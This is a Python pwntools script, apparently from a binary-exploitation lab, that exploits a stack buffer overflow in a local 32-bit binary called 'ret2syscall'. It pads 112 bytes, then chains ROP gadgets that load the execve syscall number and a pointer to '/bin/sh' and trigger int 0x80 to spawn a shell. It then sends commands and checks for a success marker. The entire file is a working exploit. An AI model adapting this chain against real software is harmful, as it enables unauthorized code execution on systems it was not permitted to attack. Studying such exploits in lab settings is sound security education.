#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, ROP, context, log, p32, process

context(arch="i386", os="linux", log_level="info")

BIN = "/root/lab2/targets/ex2a/ret2syscall"
OFFSET = 112  # gdb 实测 (ebp+4)-eax

elf = ELF(BIN, checksec=False)
rop = ROP(elf)


def gadget(insns: list[str]) -> int:
    g = rop.find_gadget(insns)
    if g is None:
        raise SystemExit(f"找不到 gadget: {' ; '.join(insns)}")
    log.info(f"{' ; '.join(insns):<34} @ {g.address:#x}")
    return g.address


pop_eax = gadget(["pop eax", "ret"])
pop_edx_ecx_ebx = gadget(["pop edx", "pop ecx", "pop ebx", "ret"])
int_80 = gadget(["int 0x80"])

binsh = next(elf.search(b"/bin/sh\x00"))
log.info(f"/bin/sh                                @ {binsh:#x}")

EXECVE = 0x0B

payload = b"".join(
    [
        b"A" * OFFSET,
        p32(pop_eax), p32(EXECVE),
        p32(pop_edx_ecx_ebx), p32(0), p32(0), p32(binsh),
        p32(int_80),
    ]
)

p = process(BIN)
p.recvuntil(b"plan to do?\n")
p.sendline(payload)
p.sendline(b"echo R2SYS_PWNED_$((6*7))")
p.sendline(b"id")
p.sendline(b"exit")
out = p.recvall(timeout=5)
p.close()

text = out.decode("utf-8", "replace")
print(text)

ok = "R2SYS_PWNED_42" in text
print("\n==== 结论 ====")
print(f"execve 生效并拿到 shell : {ok}")
print("RESULT: PASS" if ok else "RESULT: FAIL")
sys.exit(0 if ok else 1)
